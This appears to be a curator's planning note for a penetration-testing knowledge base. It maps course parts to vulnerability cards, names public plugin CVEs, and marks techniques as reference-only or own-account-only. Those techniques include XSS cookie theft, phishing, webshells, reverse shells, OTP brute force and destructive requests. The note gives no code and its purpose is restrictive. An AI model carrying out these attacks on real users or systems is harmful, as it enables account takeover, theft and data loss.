  - vuln/http-verb-tampering — verb tampering as both auth bypass (Basic-auth limited to GET) and input-filter bypass (GET-only filter vs $_REQUEST); today split across `403-and-401-bypasses.md` (auth only) and the `api-misconfig` skill (Part 30)
  - vuln/session-management (fixation / expiry / entropy / cookie flags reasoning) — partly in `hacking-with-cookies.md`; no dedicated session-lifecycle card (Part 31) — weak candidate, could stay as cardnotes
- arsenal candidates: none (all lab/textbook; named public plugin bugs — Mail Masta LFI, Site Editor 1.1.1 LFI, Email Subscribers unauth download, Nibbleblog 4.0.3 CVE-2015-6967, GetSimple 3.3.15, Simple Backup Plugin 2.7.10 traversal — are known CVE/exploit-db items, better as tech-card version triggers than arsenal primitives)
- floor flags:
  - Part 28 XSS: cookie-stealing `index.js` + PHP cookie logger, and `document.write` fake-login phishing of a victim — reference-only; BB proofs re-expressed as benign markers
  - Part 31 Session Security: XSS cookie exfil to steal admin `auth-session` and act as admin — reference-only
  - Part 30 Web Attacks: verb-tampered `reset.php` that deletes all files (destructive); IDOR chains changing another user's email/password (ATO) — only on controlled accounts
  - Part 23 API Attacks: OTP / security-question brute force that resets real users' passwords; SMS-OTP flooding (resource consumption) — floor: own accounts, low N
  - Part 27 WordPress: rockyou brute force via xmlrpc; theme-editor webshell persistence — reference-only beyond own-account no-lockout proof
  - Part 39: ReDoS (availability) — reference-only; sqlmap `--dump` — stop at one row
  - Part 1: reverse shells, sudo/SUID privesc, root SSH key reuse — infra, reference-only
  - Parts 24: physical social engineering (tailgating, impersonation) — reference-only
